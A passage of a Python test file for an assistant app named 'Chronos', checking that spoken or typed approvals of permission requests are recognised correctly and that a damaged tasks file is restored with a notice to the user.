        hear("yes")                                          # could have been said to anyone
        await until(lambda: any("If that was for me" in c for c in captions(app)))
        assert not hasattr(s, "sent")
        hear("Chronos, yes")
        await until(lambda: t.status not in tasks.ACTIVE)
        assert s.sent == "allow" and len(app.brain.asked) == before + 1
        assert _perms(decision="approved")[-1]["mic"] == "always on"
    _go(app, scenario)


def test_a_yes_to_a_question_thats_only_on_screen_is_checked_first(app, monkeypatch):
    from chronos import app as app_mod

    async def script(s, prompt):
        s.got = getattr(s, "got", None) or await s.ask_gate("Write", {"file_path": "C:/elsewhere/plan.txt"})
        await s.finish()
        return "Done."

    async def scenario():
        _script(app, script)
        for wait in ("SETTLE_S", "SETTLE_ASKED_S"):              # it hasn't found its moment yet
            monkeypatch.setattr(app_mod, wait, 60)
        t = _begin(app, needs=["files"])
        await until(lambda: app.questions)
        app.said_last, asked = "Shall I?", len(app.brain.asked)
        app._from_thread("typed", "yes")                         # that's for the conversation
        await until(lambda: len(app.brain.asked) == asked + 1 and app._quiet())
        app._from_thread("typed", "yes")
        await until(lambda: app.pending and any(c.startswith("About") for c in captions(app)))
        assert not getattr(app.sessions[0], "got", None) and len(app.brain.asked) == asked + 1
        app._from_thread("typed", "yes")
        await until(lambda: t.status not in tasks.ACTIVE)
        assert app.sessions[0].got == "allow"
    _go(app, scenario)


def test_a_damaged_tasks_file_comes_back_and_you_are_told(app):
    async def scenario():
        t = _begin(app)
        await until(lambda: t.status not in tasks.ACTIVE)
        store = app.tasks.store
        await until(lambda: store.all() and store.all()[0].status == t.status)
        store.back_up()
        store.path.write_bytes(b"{not json")
        assert [x.title for x in store.all()] == [t.title]
        await app._mention_restored()
        assert any("your tasks was damaged" in c["text"] for c in app.bus.snapshot()["cards"])
    _script(app, lambda s, prompt: _just_finish(s))
    _go(app, scenario)


async def _just_finish(s):
    await s.finish()
    return "Done."
